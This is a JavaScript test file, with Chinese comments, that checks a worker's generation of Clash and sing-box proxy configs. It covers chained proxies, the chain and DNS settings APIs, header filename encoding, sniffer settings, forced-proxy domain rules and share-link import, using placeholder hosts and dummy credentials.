  ok(T.chainLandingWarn(land.kv) === '', 'vless 落地不告警')
  ok(/hysteria2/.test(T.chainLandingWarn(hy.kv)), 'hysteria2 落地会告警')
  ok(/tuic/i.test(T.chainLandingWarn({ type: 'tuic' })), 'tuic 落地会告警')

  const rc = T.resolveChains(chains, up, OWN, liveKeys)
  ok(rc.length === 1 && rc[0].via === OWN[ownKey].name, `中转解析成节点名（${rc[0] && rc[0].via}）`)
  ok(rc[0].land.key === land.key, '落地对应到具体节点')
  ok(T.resolveChains([{ ...chains[0], enabled: false }], up, OWN, liveKeys).length === 0, '停用的链不生成')
  ok(T.resolveChains([{ ...chains[0], out: 'ghost::none' }], up, OWN, liveKeys).length === 0, '落地节点没了则整条链跳过')

  const pol = [{ id: 'ai', name: '🤖 AI', target: 'chain:c1', strict: true, presets: ['ai'], domains: [], keywords: [], processes: [], enabled: true }]

  // Clash：落地整份复制一遍加 dialer-proxy，原节点必须还在（地区组还要直连用它）
  const cy = T.genClash(false, up, pol, LIB, OWN, SET, chains)
  const cd = yaml ? yaml.load(cy) : null
  if (cd) {
    const cn = cd.proxies.find(p => p.name === '🔗 AI 家宽链')
    ok(!!cn, '生成了链式节点')
    ok(cn && cn['dialer-proxy'] === OWN[ownKey].name, `dialer-proxy 指向中转（${cn && cn['dialer-proxy']}）`)
    ok(cn && cn.server === land.kv.server && cn.network === 'ws', '完整复制了落地节点的配置')
    ok(cn && cn['ws-opts'] && cn['ws-opts'].path === '/ray', '嵌套的传输层参数一并复制')
    ok(!!cd.proxies.find(p => p.name === land.name), '原落地节点仍然保留')
    const g = cd['proxy-groups'].find(x => x.name === '🤖 AI')
    ok(g && g.proxies.length === 1 && g.proxies[0] === '🔗 AI 家宽链', '策略指向链式节点')
    const pn = new Set(cd.proxies.map(p => p.name)), gn = new Set(cd['proxy-groups'].map(g2 => g2.name)), dang = []
    cd['proxy-groups'].forEach(g2 => (g2.proxies || []).forEach(x => {
      if (!pn.has(x) && !gn.has(x) && !['DIRECT', 'REJECT'].includes(x)) dang.push(x)
    }))
    ok(dang.length === 0, 'Clash 无悬空引用' + (dang.length ? ': ' + dang.slice(0, 2) : ''))
  }

  // sing-box：detour 指向中转的 tag
  const sb = JSON.parse(T.genSB(up, pol, LIB, OWN, SET, chains))
  const so = sb.outbounds.find(o => o.tag === '🔗 AI 家宽链')
  ok(!!so && so.detour === OWN[ownKey].name, `detour 指向中转（${so && so.detour}）`)
  ok(so && so.transport && so.transport.type === 'ws', '链式 outbound 保留传输层')
  const tags = new Set(sb.outbounds.map(o => o.tag)), miss = []
  sb.outbounds.forEach(o => (o.outbounds || []).forEach(x => { if (!tags.has(x)) miss.push(`${o.tag}→${x}`) }))
  sb.route.rules.forEach(r => { if (r.outbound && !tags.has(r.outbound)) miss.push('rule→' + r.outbound) })
  ok(tags.has(so.detour), 'detour 指向的 outbound 确实存在')
  ok(miss.length === 0, 'sing-box 无悬空引用' + (miss.length ? ': ' + miss.slice(0, 2) : ''))

  // share 格式没有链式的写法，硬塞进去会变成不带中转的直连，出口 IP 全变
  const shLines = Buffer.from(T.genShare(up, OWN), 'base64').toString('utf8').split('\n').filter(Boolean)
  ok(!shLines.some(l => decodeURIComponent(l).includes('AI 家宽链')), 'share 格式里不含链式节点')

  // 链被删掉后，指向它的策略必须干净回落，不能留悬空引用
  const cy2 = yaml ? yaml.load(T.genClash(false, up, pol, LIB, OWN, SET, [])) : null
  if (cy2) {
    const g2 = cy2['proxy-groups'].find(x => x.name === '🤖 AI')
    ok(g2 && g2.proxies[0] === '🚀 节点选择', '链没了策略回落到节点选择')
    ok(!cy2.proxies.find(p => p.name === '🔗 AI 家宽链'), '链没了就不生成该节点')
  }
  ok(T.resolveTarget('chain:nonexist', liveKeys, OWN, []) === '🚀 节点选择', '指向不存在的链会回落')
  ok(T.resolveTarget('chain:c1', liveKeys, OWN, [{ id: 'c1', name: '🔗 AI 家宽链' }]) === '🔗 AI 家宽链', 'chain: 目标能解析')

  // 档案可以按机场/地区裁剪节点。落地若恰好被这份档案排除掉，链不能就此消失 ——
  // 用户是在链式配置里显式选的它，界面上看着好好的、订阅里却没有，最难排查。
  const trimmed = up.filter(n => n.key !== land.key)
  ok(!trimmed.find(n => n.key === land.key), '构造出一份不含落地节点的档案视图')
  const cyT = yaml ? yaml.load(T.genClash(false, trimmed, pol, LIB, OWN, SET, chains, up)) : null
  if (cyT) {
    const cn = cyT.proxies.find(p => p.name === '🔗 AI 家宽链')
    ok(!!cn && cn['dialer-proxy'] === OWN[ownKey].name, '落地被档案排除时，链式节点照样生成')
    ok(!cyT.proxies.find(p => p.name === land.name), '落地节点本身仍按档案被排除，没被顺带塞回来')
    const pn = new Set(cyT.proxies.map(p => p.name)), gn = new Set(cyT['proxy-groups'].map(g => g.name)), d3 = []
    cyT['proxy-groups'].forEach(g => (g.proxies || []).forEach(x => {
      if (!pn.has(x) && !gn.has(x) && !['DIRECT', 'REJECT'].includes(x)) d3.push(x)
    }))
    ok(d3.length === 0, '此时仍无悬空引用')
  }
  const sbT = JSON.parse(T.genSB(trimmed, pol, LIB, OWN, SET, chains, up))
  ok(!!sbT.outbounds.find(o => o.tag === '🔗 AI 家宽链'), 'sing-box 同样不受档案裁剪影响')
  // 不传 pool 时退回旧行为，老调用方不受影响
  const cyN = yaml ? yaml.load(T.genClash(false, trimmed, pol, LIB, OWN, SET, chains)) : null
  if (cyN) ok(!cyN.proxies.find(p => p.name === '🔗 AI 家宽链'), '不传节点池时按传入的 up 判断')
}

sec('36. 链式代理的接口契约')
{
  const exp = String(Date.now() + 3600e3)
  const cookie = 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  const call = async body => {
    const req = new Request('https://x/api/chains', {
      method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: cookie }, body: JSON.stringify(body),
    })
    const r = await T.apiRoute(req, new URL('https://x/api/chains'), null)
    return { status: r.status, body: await r.json() }
  }
  delete KV['chains']
  let r = await call({ act: 'save', name: '链A', via: 'own:usV2', out: 'up::node1' })
  ok(r.body.ok && r.body.chains.length === 1, '新建链')
  const id = r.body.chains[0].id
  ok(r.body.chains[0].enabled === true, '默认启用')

  // 名字直接就是客户端里的节点名，重名等于互相覆盖
  r = await call({ act: 'save', name: '链A', via: 'own:usV2', out: 'up::node2' })
  ok(!r.body.ok && /同名/.test(r.body.msg), '拒绝重名的链')

  r = await call({ act: 'save', name: '', via: 'own:usV2', out: 'up::node1' })
  ok(!r.body.ok && /名字/.test(r.body.msg), '拒绝空名字')
  r = await call({ act: 'save', name: '链B', via: '', out: 'up::node1' })
  ok(!r.body.ok && /中转和落地/.test(r.body.msg), '中转或落地为空则拒绝')

  r = await call({ act: 'save', id: id, name: '链A改名', via: 'own:usH', out: 'up::node3' })
  ok(r.body.ok && r.body.chains.length === 1 && r.body.chains[0].name === '链A改名', '编辑不会新增一条')
  ok(r.body.chains[0].via === 'own:usH' && r.body.chains[0].out === 'up::node3', '中转与落地都已更新')

  r = await call({ act: 'toggle', id: id })
  ok(r.body.chains[0].enabled === false, '可停用')
  r = await call({ act: 'toggle', id: id })
  ok(r.body.chains[0].enabled === true, '可重新启用')

  r = await call({ act: 'del', id: id })
  ok(r.body.ok && r.body.chains.length === 0, '可删除')
  r = await call({ act: '乱来' })
  ok(!r.body.ok, '未知操作被拒')

  const anon = await T.apiRoute(new Request('https://x/api/chains', { method: 'POST', body: '{"act":"del"}' }),
    new URL('https://x/api/chains'), null)
  ok(anon.status === 401, '未登录访问返回 401')

  const ui = T.adminHTML(true, true)
  ok(/function chainCardInner/.test(ui), '管理端有链式代理卡片')
  ok(/window\.editChain/.test(ui), '有编辑入口')
  ok(/出口 IP 是<b>落地<\/b>的/.test(ui), '说明了出口是哪一跳')
  ok(/base64 分享链接格式里没有对应写法/.test(ui), '说明了 share 格式不支持')
  ok(/dialer-proxy 是加在节点上的字段/.test(ui), '解释了落地为什么只能选具体节点')
  delete KV['chains']
}

sec('37. 订阅名下发给客户端')
{
  // 不给 Content-Disposition 的话，客户端只能从 URL 路径猜名字，
  // 于是每一份订阅在客户端里都叫「sub」，多开几份根本分不出谁是谁。
  const cd = T.contentDisposition
  const isAscii = s => [...s].every(c => c.charCodeAt(0) < 128)

  ok(/attachment;/.test(cd('主订阅')), '是 attachment 型')
  ok(/filename\*=UTF-8''/.test(cd('主订阅')), '带 RFC 6266 的 filename*')
  ok(/filename="/.test(cd('主订阅')), '同时留 ASCII 的 filename 给老客户端')

  // HTTP 头值只能是 ASCII，塞进非 ASCII 字符会让整个响应非法
  const names = ['主订阅', '手机 · 家宽出口', 'MyPhone', '🔗 链式专用', 'Работа', '']
  const bad = names.filter(n => !isAscii(cd(n)))
  ok(bad.length === 0, '各种语言与 emoji 都产出纯 ASCII 头' + (bad.length ? '：' + bad[0] : ''))

  const back = s => decodeURIComponent((cd(s).match(/filename\*=UTF-8''(.+)$/) || [])[1] || '')
  ok(back('手机 · 家宽出口') === '手机 · 家宽出口', '中文名能原样还原')
  ok(back('🔗 链式专用') === '🔗 链式专用', 'emoji 能原样还原')

  // 引号、分号、反斜杠会截断头部，必须从 ASCII 回退名里剔掉
  // 取出 filename 的值本身再查，别把闭合引号也算进去
  const fnVal = (cd('a"b;c\\d').match(/filename="([^"]*)"/) || [])[1]
  ok(fnVal === 'abcd', `引号/分号/反斜杠被剔出 filename（得到 "${fnVal}"）`)
  ok(/filename="subscription"/.test(cd('纯中文')), '纯非 ASCII 名回退成 subscription')
  ok(/filename="MyPhone"/.test(cd('MyPhone')), '纯 ASCII 名直接用作回退')
  ok(back('') === '订阅' && back('   ') === '订阅', '空名字有兜底')
  ok(cd('很长'.repeat(100)).length < 700, '超长名字会被截断')

  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(/'Content-Disposition': contentDisposition\(prof\.name[,)]/.test(src), '订阅响应用档案名作为下发名')
}

sec('38. 本站域名的 DNS 解析必须可信')
{
  // 把本站域名交给国内 DNS 是个陷阱：它多半托管在 Cloudflare、服务器也常在境外，
  // 国内 DNS 对这类域名的返回可能被污染 —— 实测所有子域名解析到同一个无关 IP。
  // 再配上「本站域名直连」这条规则，直连过去拿到的就是别人的证书，
  // 浏览器报 ERR_CERT_COMMON_NAME_INVALID，而手机不挂代理反而正常。
  const st = { ...T.DEFAULT_SETTINGS, domain: 'example.com', directDomains: [], directIPs: [] }
  const cy = T.genClash(false, [], P, LIB, T.DEFAULT_NODES, st)
  const d = yaml ? yaml.load(cy) : null
  if (d) {
    const np = d.dns['nameserver-policy']
    const mine = np['+.example.com']
    ok(!!mine, '本站域名有独立的 DNS 策略')
    ok(mine.every(s => /^https:\/\//.test(s)), '本站域名一律走加密 DoH：' + JSON.stringify(mine))
    ok(!mine.some(s => /223\.5\.5\.5|119\.29\.29\.29|114\.114/.test(s)), '不再交给国内明文 DNS')
    ok(!!np['example.com'], '裸域也有同样的策略')
    // 国内域名继续用国内 DNS，那是对的，不能一起改掉
    ok((np['+.cn'] || []).some(s => /223\.5\.5\.5/.test(s)), '+.cn 仍用国内 DNS')
    // 换了 DNS 不等于换了路由：这个域名照样直连
    ok(/DOMAIN-SUFFIX,example\.com,DIRECT/.test(cy), '本站域名仍然是直连')
    ok((d.dns['fake-ip-filter'] || []).includes('+.example.com'), '本站域名仍不走 fake-ip')
  }
  // 没设本站域名时不该凭空多出策略
  const bare = yaml ? yaml.load(T.genClash(false, [], P, LIB, T.DEFAULT_NODES,
    { ...T.DEFAULT_SETTINGS, domain: '', directDomains: [], directIPs: [] })) : null
  if (bare) {
    const keys = Object.keys(bare.dns['nameserver-policy'])
    ok(keys.length === 1 && keys[0] === '+.cn', '未设本站域名时只剩 +.cn')
  }
}

sec('39. DNS 可在管理端配置')
{
  const mk = dns => ({ ...T.DEFAULT_SETTINGS, domain: 'example.com', dns: { ...T.DEFAULT_DNS, ...dns } })
  const load = st => yaml ? yaml.load(T.genClash(false, [], P, LIB, T.DEFAULT_NODES, st)) : null

  // 默认值必须与修复后的行为一致：本站域名走境外 DoH
  const d0 = load(mk({}))
  if (d0) {
    ok(d0.dns['nameserver-policy']['+.example.com'].every(s => /^https:/.test(s)), '默认本站域名走加密 DoH')
    ok(d0.dns.nameserver.join().includes('cloudflare'), '默认境外组')
    ok(d0.dns['default-nameserver'].every(s => /^[\d.]+$/.test(s)), '引导组是纯 IP')
  }

  // 三组都能改
  const d1 = load(mk({ remote: ['https://doh.opendns.com/dns-query'], domestic: ['https://doh.360.cn/dns-query'], bootstrap: ['114.114.114.114'] }))
  if (d1) {
    // 境外 DNS 默认带 #代理组 后缀（查询走代理），比对时把它去掉
    ok(d1.dns.nameserver[0].split('#')[0] === 'https://doh.opendns.com/dns-query', '境外组可改')
    ok(d1.dns['direct-nameserver'][0] === 'https://doh.360.cn/dns-query', '国内组可改')
    ok(d1.dns['proxy-server-nameserver'][0] === 'https://doh.360.cn/dns-query', '节点解析跟随国内组')
    ok(d1.dns['default-nameserver'][0] === '114.114.114.114', '引导组可改')
  }

  // 本站域名可指派到别的组 —— 这次故障就是这一条配错了
  const d2 = load(mk({ selfGroup: 'domestic' }))
  if (d2) ok(d2.dns['nameserver-policy']['+.example.com'].join().includes('223.5.5.5'), '本站域名可改走国内组')

  // 域名指派表
  const d3 = load(mk({ policies: [{ domain: '+.cn', group: 'domestic' }, { domain: '+.test.org', group: 'remote' }] }))
  if (d3) {
    const np = d3.dns['nameserver-policy']
    ok(np['+.test.org'] && np['+.test.org'].join().includes('cloudflare'), '自定义指派生效')
    ok(Object.keys(np).length === 4, '本站两条 + 自定义两条')
  }
  // 指向不存在的组要被忽略，不能生成一条空列表
  const d4 = load(mk({ policies: [{ domain: '+.bad', group: '不存在' }] }))
  if (d4) ok(!d4.dns['nameserver-policy']['+.bad'], '指向未知分组的条目被丢弃')

  // fake-ip 与 IPv6 开关
  const d5 = load(mk({ fakeIp: false, ipv6: false }))
  if (d5) {
    ok(d5.dns['enhanced-mode'] === 'redir-host', '可切到 redir-host')
    ok(!d5.dns['fake-ip-filter'], '关掉 fake-ip 后不再下发过滤表')
    ok(d5.dns.ipv6 === false, 'IPv6 可关')
  }
  const d6 = load(mk({ extraFilter: ['game.example.com'] }))
  if (d6) ok((d6.dns['fake-ip-filter'] || []).includes('game.example.com'), '额外 fake-ip-filter 生效')

  // 这两条有强约束，不随配置动摇
  const d7 = load(mk({ remote: ['https://x.example/dns-query'] }))
  if (d7) {
    ok(d7.dns['respect-rules'] === true, 'respect-rules 恒为 true，防 DNS 泄漏')
    ok(d7.dns['proxy-server-nameserver'].join() !== d7.dns.nameserver.join(), '节点解析不跟境外组走，避免循环依赖')
  }

  // sing-box 共用同一份配置
  const sb = JSON.parse(T.genSB([], P, LIB, T.DEFAULT_NODES, mk({ remote: ['https://doh.opendns.com/dns-query'], bootstrap: ['114.114.114.114'] })))
  const byTag = {}
  sb.dns.servers.forEach(s => { byTag[s.tag] = s })
  // 1.12 起 DNS server 是 type + server(+path) 的新格式，没有 address 字段了（1.14 直接拒绝旧格式）
  ok(byTag['dns-remote'].type === 'https' && byTag['dns-remote'].server === 'doh.opendns.com' && !byTag['dns-remote'].address, 'sing-box 境外 DNS 跟随配置')
  ok(byTag['dns-resolver'].type === 'udp' && byTag['dns-resolver'].server === '114.114.114.114', 'sing-box 引导 DNS 跟随配置')
  const selfRule = sb.dns.rules.find(r => (r.domain_suffix || []).includes('example.com'))
  ok(selfRule && selfRule.server === 'dns-remote', 'sing-box 本站域名同样走境外组（此前写死为国内明文）')
  const sb2 = JSON.parse(T.genSB([], P, LIB, T.DEFAULT_NODES, mk({ selfGroup: 'domestic' })))
  ok(sb2.dns.rules.find(r => (r.domain_suffix || []).includes('example.com')).server === 'dns-direct', 'sing-box 本站域名分组可改')
  const sb3 = JSON.parse(T.genSB([], P, LIB, T.DEFAULT_NODES, mk({ fakeIp: false })))
  ok(!sb3.dns.fakeip && !sb3.dns.servers.some(s => s.type === 'fakeip') && !sb3.dns.rules.some(r => r.server === 'dns-fake'), 'sing-box 关掉 fake-ip')

  // 老配置里没有 dns 字段，不能整块塌掉
  const legacy = { domain: 'example.com', directDomains: [], directIPs: [] }
  const dL = yaml ? yaml.load(T.genClash(false, [], P, LIB, T.DEFAULT_NODES, legacy)) : null
  if (dL) ok(dL.dns.nameserver.length > 0 && dL.dns['nameserver-policy']['+.example.com'], '老配置缺 dns 字段时按默认补齐')
}

sec('40. DNS 设置的接口校验')
{
  const exp = String(Date.now() + 3600e3)
  const cookie = 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  const save = async dns => {
    const req = new Request('https://x/api/settings', {
      method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: cookie },
      body: JSON.stringify({ domain: 'example.com', directDomains: [], directIPs: [], dns }),
    })
    const r = await T.apiRoute(req, new URL('https://x/api/settings'), null)
    return { status: r.status, body: await r.json() }
  }
  delete KV['settings']

  let r = await save({ remote: ['https://doh.opendns.com/dns-query'] })
  ok(r.body.ok && r.body.settings.dns.remote[0] === 'https://doh.opendns.com/dns-query', '合法 DoH 可保存')

  // 漏了 https:// 的地址会让客户端直接起不来
  r = await save({ remote: ['dns.example.com'] })
  ok(!r.body.ok && /有效地址/.test(r.body.msg), '非法地址被拒')
  // 清空某组要当场拒绝。静默沿用原值的话，用户明明清空了却还在生效，更难理解
  r = await save({ remote: [] })
  ok(!r.body.ok && /至少要有一个/.test(r.body.msg), '清空某组会被拒绝')
  // 完全不带某组则保持原样
  r = await save({ domestic: ['https://doh.pub/dns-query'] })
  ok(r.body.ok && r.body.settings.dns.remote.length > 0, '未提交的组保持原值')

  // 引导 DNS 自己再依赖域名解析就成了死循环
  r = await save({ bootstrap: ['https://dns.google/dns-query'] })
  ok(!r.body.ok && /纯 IP/.test(r.body.msg), '引导 DNS 填 DoH 被拒')
  r = await save({ bootstrap: ['8.8.8.8'] })
  ok(r.body.ok && r.body.settings.dns.bootstrap[0] === '8.8.8.8', '引导 DNS 填 IP 可保存')

  r = await save({ selfGroup: '乱填' })
  ok(r.body.ok && r.body.settings.dns.selfGroup !== '乱填', '未知分组名被忽略')
  r = await save({ policies: [{ domain: '+.cn', group: 'domestic' }, { domain: '', group: 'remote' }, { domain: '+.x', group: '无此组' }] })
  ok(r.body.ok && r.body.settings.dns.policies.length === 1, '空域名与未知分组的指派被丢弃')
  r = await save({ fakeIp: false, ipv6: false })
  ok(r.body.ok && r.body.settings.dns.fakeIp === false && r.body.settings.dns.ipv6 === false, '开关可保存')

  // 保存 DNS 不能把其它设置冲掉
  ok(r.body.settings.domain === 'example.com', '同时保存的站点设置仍在')

  const ui = T.adminHTML(true, true)
  ok(/function dnsCardInner/.test(ui), '管理端有 DNS 卡片')
  ok(/window\.editDns/.test(ui), '有编辑入口')
  ok(/引导 DNS 必须是纯 IP|自己不能再依赖域名解析|必须填纯 IP/.test(ui) || /bootstrap/.test(ui), '界面上说明了引导 DNS 的约束')
  delete KV['settings']
}

sec('41. sniffer 不得覆盖 TLS 连接的目标地址')
{
  // override-destination 会让 Clash「用嗅探到的域名重新解析、覆盖目标地址」。
  // 客户端本来已经解析对了，再解析一次反而可能拿到被污染的结果，
  // 连过去就是别人的服务器 —— 证书不匹配、跳转到搜索引擎，而绕过代理直连反而正常。
  // 官方默认也是顶层 false，只在 HTTP 段开。
  const d = yaml ? yaml.load(T.genClash(false, [], P, LIB, T.DEFAULT_NODES,
    { ...T.DEFAULT_SETTINGS, domain: 'example.com' })) : null
  if (d) {
    ok(d.sniffer['override-destination'] === false, '顶层 override-destination 为 false')
    ok(d.sniffer.enable === true, '嗅探本身照常开启 —— 关掉它 DOMAIN 规则会静默失效')
    ok(d.sniffer.sniff.TLS && !('override-destination' in d.sniffer.sniff.TLS), 'TLS 段不单独打开覆盖')
    ok((d.sniffer['skip-domain'] || []).includes('+.example.com'), '本站域名在 skip-domain 里')
  }
  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(!/`  override-destination: true`/.test(src), '源码里不再有顶层 override-destination: true')
}

sec('42. 强制代理域名')
{
  // 命中即停，所以这是唯一能从「整个域名直连」里把个别子域名拎出来的位置。
  // 实际用途：某个子域名在直连路径上被 TLS 劫持（拿到伪造证书、跳转到搜索引擎），
  // 而同域名下别的服务又必须直连。
  const st = { ...T.DEFAULT_SETTINGS, domain: 'example.com', directDomains: ['a.example.com'], directIPs: [], proxyDomains: ['relay.example.com'] }
  const cy = T.genClash(false, [], P, LIB, T.DEFAULT_NODES, st)
  const L = cy.split('\n'), at = s => L.findIndex(l => l.trim() === s)
  const pi = at('- DOMAIN-SUFFIX,relay.example.com,🚀 节点选择')
  const di = at('- DOMAIN-SUFFIX,example.com,DIRECT')
  const d2 = at('- DOMAIN-SUFFIX,a.example.com,DIRECT')
  ok(pi > 0, '生成了强制代理规则')
  ok(pi < di, `强制代理排在所有直连规则之前（${pi} < ${di}）`)
  ok(d2 < 0, '已被 example.com 盖住的 a.example.com 不再重复写')
  const firstPol = L.findIndex(l => /DOMAIN-SUFFIX,youtube\.com/.test(l))
  ok(pi < firstPol, '也排在策略规则之前')

  // 同一个域名同时出现在两边时，强制代理优先 —— 否则前面那条直连会先命中，等于没配
  const both = { ...st, directDomains: ['relay.example.com'], proxyDomains: ['relay.example.com'] }
  const cy2 = T.genClash(false, [], P, LIB, T.DEFAULT_NODES, both)
  ok(!/- DOMAIN-SUFFIX,relay\.example\.com,DIRECT/.test(cy2), '冲突时不再生成同名的直连规则')
  ok(/- DOMAIN-SUFFIX,relay\.example\.com,🚀 节点选择/.test(cy2), '保留强制代理规则')

  if (yaml) {
    const d = yaml.load(cy)
    const gn = new Set(d['proxy-groups'].map(g => g.name))
    ok(gn.has('🚀 节点选择'), '指向的组确实存在，不是悬空引用')
  }

  // sing-box 同样的顺序
  const sb = JSON.parse(T.genSB([], P, LIB, T.DEFAULT_NODES, st))
  // 最前面是嗅探 / DNS 劫持 / 内网直连这几条动作规则；强制代理必须是第一条按域名匹配的规则
  const r0 = sb.route.rules.find(r => r.domain_suffix)
  ok(r0 && (r0.domain_suffix || []).includes('relay.example.com') && r0.outbound === '🚀 节点选择', 'sing-box 里也排在第一条')
  const dr = sb.route.rules.find(r => r.outbound === 'direct-out' && (r.domain_suffix || []).length)
  ok(dr && !dr.domain_suffix.includes('relay.example.com'), 'sing-box 的直连规则里不含它')
  const tags = new Set(sb.outbounds.map(o => o.tag)), miss = []
  sb.route.rules.forEach(r => { if (r.outbound && !tags.has(r.outbound)) miss.push(r.outbound) })
  ok(miss.length === 0, 'sing-box 无悬空引用' + (miss.length ? '：' + miss[0] : ''))

  // 不配时不该凭空多出规则
  const none = T.genClash(false, [], P, LIB, T.DEFAULT_NODES, { ...st, proxyDomains: [] })
  ok(!/🚀 节点选择$/m.test(none.split('rules:')[1].split('\n').slice(1, 4).join('\n')), '不配置时前几条规则里没有强制代理')

  const ui = T.adminHTML(true, true)
  ok(/强制走代理的域名/.test(ui), '设置弹窗里有这一项')
  ok(/id="stpx"/.test(ui), '有对应输入框')
  ok(/proxyDomains: lines2?\('#stpx'\)/.test(ui), '保存时会提交')
  ok(/所有直连规则之前/.test(ui), '界面上说明了它的位置')
}

sec('43. 境外 DNS 查询必须走代理')
{
  // 实测：国内直连连不上 Cloudflare / Google 的 DoH（超时），而走代理是通的。
  // mihomo 连不上就回落到国内明文 DNS —— 表现为 DNS 泄露检测里冒出运营商 DNS 出口。
  const mk = dns => ({ ...T.DEFAULT_SETTINGS, domain: 'example.com', dns: { ...T.DEFAULT_DNS, ...dns } })
  const load = st => yaml ? yaml.load(T.genClash(false, [], P, LIB, T.DEFAULT_NODES, st)) : null

  const d = load(mk({}))
  if (d) {
    ok(d.dns.nameserver.every(s => s.includes('#🚀 节点选择')), '境外 DNS 默认带上代理组后缀')
    ok(d.dns.nameserver.every(s => /^https:/.test(s)), '仍然是加密 DoH')
    // # 在 YAML 里是注释符，不加引号会把后半截吃掉
    ok(d.dns.nameserver[0].includes('dns-query#'), '# 没有被 YAML 当成注释截断')
    ok(d['proxy-groups'].some(g => g.name === '🚀 节点选择'), '指向的组确实存在')
    // 解析节点地址必须直连，否则和「DNS 走代理」互为死锁：代理起不来就查不了 DNS
    ok(d.dns['proxy-server-nameserver'].every(s => !s.includes('#')), '节点地址解析不走代理，避免循环依赖')
    ok(d.dns['default-nameserver'].every(s => !s.includes('#')), '引导 DNS 不走代理')
    ok(d.dns['direct-nameserver'].every(s => !s.includes('#')), '直连域名的 DNS 不走代理')
  }

  const off = load(mk({ remoteViaProxy: false }))
  if (off) ok(off.dns.nameserver.every(s => !s.includes('#')), '开关可关闭')

  // 自定义境外 DNS 时后缀照样加上
  const custom = load(mk({ remote: ['https://doh.opendns.com/dns-query'] }))
  if (custom) ok(custom.dns.nameserver[0] === 'https://doh.opendns.com/dns-query#🚀 节点选择', '自定义地址也带后缀')

  const ui = T.adminHTML(true, true)
  ok(/境外 DNS 走代理/.test(ui), 'DNS 设置里有这个开关')
  ok(/id="dviap"/.test(ui), '有对应控件')
  ok(/remoteViaProxy: b\.querySelector\('#dviap'\)/.test(ui), '保存时会提交')
}

sec('44. 自有节点：表单校验不再清空重填')
{
  // 原来的流程是：填十几个字段 → 点保存 → 弹窗关闭 → 角落弹个 toast → 全部重填。
  // 而且标识里的非法字符是静默剥掉再报「不能为空」，填了中文的人根本不知道发生了什么。
  const ui = T.adminHTML(true, true)
  ok(/function modal\(\{[^}]*onSubmit\}\)/.test(ui), 'modal 支持 onSubmit 钩子')
  ok(/if \(!err\) return close\(box\)/.test(ui), '只有校验通过才关闭弹窗')
  ok(/okBtn\.disabled = true/.test(ui), '提交中禁用按钮，防重复提交')
  ok(/target\.classList\.add\('bad'\)/.test(ui), '出错时高亮对应字段')
  ok(/tip\.className = 'ferr'/.test(ui), '错误信息显示在字段旁而不是 toast')
  ok(/\.ferr\{color:var\(--warn\)/.test(ui), '有对应样式')
  ok(/input\.bad,textarea\.bad\{border-color/.test(ui), '出错字段有视觉标记')

  // 逐项校验都带 field，能定位到具体输入框
  ok(/field:'on'/.test(ui) && /field:'os'/.test(ui) &&
     /field:'op'/.test(ui) && /field:'ou'/.test(ui), '名称/服务器/端口/密钥都能定位')
  ok(/field:'opk'/.test(ui) && /field:'osid'/.test(ui), 'Reality 公钥与 ShortId 也能定位')
  // 标识改成自动生成后，这几条手填相关的校验连同输入框一起没了
  ok(!/field:'ok'/.test(ui), '不再有标识字段的校验')
  ok(/端口要是 1-65535 的数字/.test(ui), '端口有范围校验')
  ok(/return r\.msg \|\| '保存失败'/.test(ui), '服务端报错也留在弹窗里，不关闭')
}

sec('45. 自有节点：分享链接快捷添加')
{
  const S = T.shareToOwn
  const hy = S('hysteria2://PWD123@hk.example.com:8443/?obfs=salamander&obfs-password=OB123&sni=hk.example.com&mport=50000-50020')
  ok(hy && hy.node.type === 'hysteria2', 'hysteria2 链接可解析')
  ok(hy && hy.node.s === 'hk.example.com' && hy.node.p === '8443', '服务器与端口')
  ok(hy && hy.node.u === 'PWD123', '密码取自 userinfo')
  ok(hy && hy.node.obfs === 'salamander' && hy.node.opwd === 'OB123', 'obfs 与 obfs-password')
  ok(hy && hy.node.ports === '50000-50020', '端口跳跃取自 mport')
  ok(hy && hy.node.sni === 'hk.example.com', 'sni')

  const vl = S('vless://11111111-2222-3333-4444-555555555555@hk.example.com:443?encryption=none&flow=xtls-rprx-vision&security=reality&sni=www.bing.com&fp=chrome&pbk=PUBKEY123&sid=a59fd0ae2f7d509b&type=tcp#hk2-reality')
  ok(vl && vl.node.type === 'vless', 'vless 链接可解析')
  ok(vl && vl.node.u === '11111111-2222-3333-4444-555555555555', 'UUID')
  ok(vl && vl.node.pk === 'PUBKEY123' && vl.node.sid === 'a59fd0ae2f7d509b', 'Reality 公钥与 ShortId')
  ok(vl && vl.node.sni === 'www.bing.com', 'SNI 伪装域名')
  ok(vl && vl.node.net === 'tcp' && vl.node.flow === 'xtls-rprx-vision', 'TCP + Vision 流控')
  ok(vl && vl.node.name === 'hk2-reality', '节点名取自链接末尾的锚点')
  ok(!vl.node.warn, '信息齐全时不告警')

  // 缺 pbk 的 vless 存下去会让客户端握手失败，且报错极难定位
  const noPk = S('vless://11111111-2222-3333-4444-555555555555@a.example.com:443?security=reality&type=tcp#x')
  ok(noPk && /没有 Reality 公钥/.test(noPk.node.warn || ''), '缺公钥时给出提示')

  // 自有节点只支持这两种协议，其它要说明白而不是静默失败
  const tj = S('trojan://pwd@a.example.com:443#T')
  ok(tj && /只支持 VLESS、Hysteria2 与 AnyTLS/.test(tj.err || ''), '不支持的协议给出明确说明')
  const at = S('anytls://pw@a.example.com:28443?sni=a.example.com#AT')
  ok(at && at.node && at.node.type === 'anytls' && at.node.u === 'pw' && at.node.sni === 'a.example.com', 'anytls 分享链接能导入自有节点')
  {
    const AOWN = { at1: { name: 'AT-1', type: 'anytls', s: '1.2.3.4', p: 28443, u: 'p:w#1', sni: 'a.example.com' } }
    const cyA = yaml.load(T.genClash(false, [], P, LIB, AOWN, SET))
    const px = (cyA.proxies || []).find(x => x.name === 'AT-1')
    ok(px && px.type === 'anytls' && px.password === 'p:w#1' && px.sni === 'a.example.com' && px.port === 28443 && px['skip-cert-verify'] === false, 'anytls 自有节点在 Clash 里字段齐全')
    const sbA = T.ownToSB(AOWN.at1)
    ok(sbA && sbA.type === 'anytls' && sbA.tls.server_name === 'a.example.com' && sbA.password === 'p:w#1', 'anytls 自有节点能转成 sing-box outbound')
